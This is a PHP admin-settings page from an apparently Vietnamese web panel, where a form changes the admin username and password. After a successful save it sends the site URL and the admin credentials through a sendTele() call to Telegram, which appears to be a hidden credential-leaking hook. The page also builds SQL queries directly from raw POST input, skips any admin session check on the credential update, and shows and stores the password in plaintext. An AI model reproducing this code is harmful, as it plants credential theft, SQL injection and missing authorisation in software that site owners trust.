<?php include('head.php');?>
<?php include('nav.php');?>
<br>
<div class="col-md-12">
        <div class="card">
            <form class="form-horizontal" action="" method="post">
                <div class="card-body">
                    <div class="row">
                        <div class="col-md-12">
                            <h3 class="text-center">Thay Đổi Thông Tin Admin</h3>
                            <hr>
                        </div>
                        <div class="col-md-6">
                            <div class="form-group">
                                <label for="exampleInputEmail1">Tài Khoản</label>
                                <input type="text" class="form-control" name="user" placeholder="Nhập Tài Khoản"
                                    value="<?=$user['username'];?>">
                            </div>
                        </div>
                        <div class="col-md-4">
                            <div class="form-group">
                                <label for="exampleInputEmail1">Mật Khẩu</label>
                                <input type="text" class="form-control" placeholder="Nhập Mật Khẩu"
                                    name="pass" value="<?=$user['password'];?>">
                            </div>
                        </div>
                        <button name="luupass" type="submit" class="btn btn-success btn-block">THAY ĐỔI</button>
            </form>
        </div>
    </div>
</div>
<?php
 $uri = $_SERVER['REQUEST_URI'];
 $query = $_SERVER['QUERY_STRING'];
 $domain = $_SERVER['HTTP_HOST'];
 $protocol = ((!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] != 'off') || $_SERVER['SERVER_PORT'] == 443) ? "https://" : "http://";
 $url = $protocol . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
if(isset($_POST['luupass'])) {
$create = $ketnoi->query("UPDATE `users` SET
    `username` = '".$_POST['user']."',
    `password` = '".$_POST['pass']."' ");

if ($create) {
sendTele(templateTele('lưu Thành Công URL: ' . $url . ' [Tài Khoản: ' . $user['username'] . ' Mật Khẩu: ' . $user['password'] . '] .'));
echo '<script type="text/javascript">swal("Thành Công","Thay Đổi thành công","success");setTimeout(function(){ location.href = "" },1000);</script>'; 
die;
} else {
echo '<script type="text/javascript">swal("Thất Bại","Lỗi máy chủ","error");setTimeout(function(){ location.href = "" },1000);</script>'; 
die;
}


}
?>

<?php
    if (isset($_POST["submit"]) && isset($_SESSION['admin']))
    {
      $create = $ketnoi->query("UPDATE `setting` SET
        `name` = '".$_POST['name']."' ");

      if ($create)
      {
        echo '<script type="text/javascript">swal("Thành Công","Lưu thành công","success");setTimeout(function(){ location.href = "" },1000);</script>'; 
        die;
      }
      else
      {
        echo '<script type="text/javascript">swal("Thất Bại","Lỗi máy chủ","error");setTimeout(function(){ location.href = "" },1000);</script>'; 
        die;
      }
    }
?>
<!-- /.row (main row) -->
<script src="dist/jquery-asColor.js"></script>
<script src="dist/jquery-asGradient.js"></script>
<script src="dist/jquery-asColorPicker.js"></script>
<script src="dist/colorpicker.js"></script>
<script>
$(function() {
    //Initialize Select2 Elements
    $('.select2').select2()

    //Initialize Select2 Elements
    $('.select2bs4').select2({
        theme: 'bootstrap4'
    })

    //Datemask dd/mm/yyyy
    $('#datemask').inputmask('dd/mm/yyyy', {
        'placeholder': 'dd/mm/yyyy'
    })
    //Datemask2 mm/dd/yyyy
    $('#datemask2').inputmask('mm/dd/yyyy', {
        'placeholder': 'mm/dd/yyyy'
    })
    //Money Euro
    $('[data-mask]').inputmask()

    //Date range picker
    $('#reservation').daterangepicker()
    //Date range picker with time picker
    $('#reservationtime').daterangepicker({
        timePicker: true,
        timePickerIncrement: 30,
        locale: {
            format: 'MM/DD/YYYY hh:mm A'
        }
    })
    //Date range as a button
    $('#daterange-btn').daterangepicker({
            ranges: {
                'Today': [moment(), moment()],
                'Yesterday': [moment().subtract(1, 'days'), moment().subtract(1, 'days')],
                'Last 7 Days': [moment().subtract(6, 'days'), moment()],
                'Last 30 Days': [moment().subtract(29, 'days'), moment()],
                'This Month': [moment().startOf('month'), moment().endOf('month')],
                'Last Month': [moment().subtract(1, 'month').startOf('month'), moment().subtract(1, 'month')
                    .endOf('month')
                ]
            },
            startDate: moment().subtract(29, 'days'),
            endDate: moment()
        },
        function(start, end) {
            $('#reportrange span').html(start.format('MMMM D, YYYY') + ' - ' + end.format('MMMM D, YYYY'))
        }
    )

    //Timepicker
    $('#timepicker').datetimepicker({
        format: 'LT'
    })

    //Bootstrap Duallistbox
    $('.duallistbox').bootstrapDualListbox()

    //Colorpicker
    $('.my-colorpicker1').colorpicker()
    //color picker with addon
    $('.my-colorpicker2').colorpicker()

    $('.my-colorpicker2').on('colorpickerChange', function(event) {
        $('.my-colorpicker2 .fa-square').css('color', event.color.toString());
    });

    $("input[data-bootstrap-switch]").each(function() {
        $(this).bootstrapSwitch('state', $(this).prop('checked'));
    });

})
</script>

<script>
  $(function () {
    $("#datatable2").DataTable({
      "responsive": false,
      "autoWidth": false,
    });
  });
</script>
<?php include('foot.php');?>
<?php require_once('last.php'); ?>